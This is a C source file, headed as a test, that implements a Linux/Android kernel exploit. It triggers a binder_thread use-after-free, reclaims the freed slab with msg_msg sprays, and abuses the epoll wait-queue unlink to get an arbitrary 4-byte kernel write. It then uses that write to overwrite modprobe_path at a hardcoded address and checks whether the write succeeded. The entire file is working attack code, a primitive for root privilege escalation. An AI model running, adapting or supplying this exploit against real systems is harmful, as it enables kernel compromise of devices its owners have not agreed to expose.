// Test: msg_msg-controlled binder UAF unlink -> arbitrary kernel write.
// Verify by overwriting modprobe_path and reading /proc/sys/kernel/modprobe.
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <sys/msg.h>
#include <sys/mman.h>
#include <errno.h>
#define BINDER_THREAD_EXIT 0x40046208ul
#define BINDER_SET_MAX_THREADS 0x40046205ul
#define MODPROBE_PATH 0xc1112f4cul   // from kallsyms

static void show_modprobe(const char *tag){
    char b[256]={0}; int fd=open("/proc/sys/kernel/modprobe",O_RDONLY);
    if(fd>=0){read(fd,b,sizeof(b)-1);close(fd);}
    fprintf(stderr,"[%s] modprobe_path = %s\n",tag,b);
}

// write 4 bytes `val` to kernel address `addr` via controlled unlink.
// val must be a mapped writable user address (side-effect writes addr to val+4).
static int kwrite4(unsigned long addr, unsigned long val){
    int binder_fd=open("/dev/binder",O_RDONLY);
    if(binder_fd<0){perror("binder");return -1;}
    int epfd=epoll_create(64);
    struct epoll_event ev={.events=EPOLLIN};
    int mt=2; ioctl(binder_fd,BINDER_SET_MAX_THREADS,&mt);
    epoll_ctl(epfd,EPOLL_CTL_ADD,binder_fd,&ev);

    int qid=msgget(0x1234,0666|IPC_CREAT);
    // msg text 284 bytes -> msg_msg total 308 -> kmalloc-512 (matches binder_thread)
    struct { long mtype; char data[284]; } msg;
    memset(&msg,0,sizeof(msg));
    msg.mtype=1;
    // wait.head.next @ slab+0x54 = data+0x3C ; wait.head.prev @ slab+0x58 = data+0x40
    *(unsigned long*)(msg.data+0x3C)=val;   // next
    *(unsigned long*)(msg.data+0x40)=addr;  // prev
    // also set wait.lock @ slab+0x50 = data+0x38 to 0 (unlocked)
    *(unsigned long*)(msg.data+0x38)=0;

    ioctl(binder_fd,BINDER_THREAD_EXIT,NULL);   // free binder_thread slab
    // reallocate slab with controlled msg_msg
    if(msgsnd(qid,&msg,284,0)<0){perror("msgsnd");close(binder_fd);close(epfd);return -1;}
    // unlink: __list_del(prev=addr, next=val) -> *(addr)=val ; *(val+4)=addr
    epoll_ctl(epfd,EPOLL_CTL_DEL,binder_fd,&ev);

    // drain the message so the slab can be reused next attempt
    struct { long mtype; char data[284]; } rcv;
    msgrcv(qid,&rcv,284,0,IPC_NOWAIT);
    close(binder_fd);close(epfd);
    return 0;
}

int main(void){
    setvbuf(stderr,NULL,_IONBF,0);
    // map a page covering val and val+4 (side-effect target)
    unsigned long val=0x41414141ul; // "AAAA"
    void *m=mmap((void*)0x41414000,0x2000,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED,-1,0);
    if(m==MAP_FAILED){perror("mmap");return 1;}
    show_modprobe("before");
    for(int i=0;i<8;i++){
        kwrite4(MODPROBE_PATH,val);
        char b[256]={0};int fd=open("/proc/sys/kernel/modprobe",O_RDONLY);
        if(fd>=0){read(fd,b,sizeof(b)-1);close(fd);}
        fprintf(stderr,"attempt %d: modprobe=%.16s\n",i+1,b);
        if(b[0]=='A'&&b[1]=='A'&&b[2]=='A'&&b[3]=='A'){fprintf(stderr,"SUCCESS: kernel write works!\n");break;}
    }
    show_modprobe("after");
    return 0;
}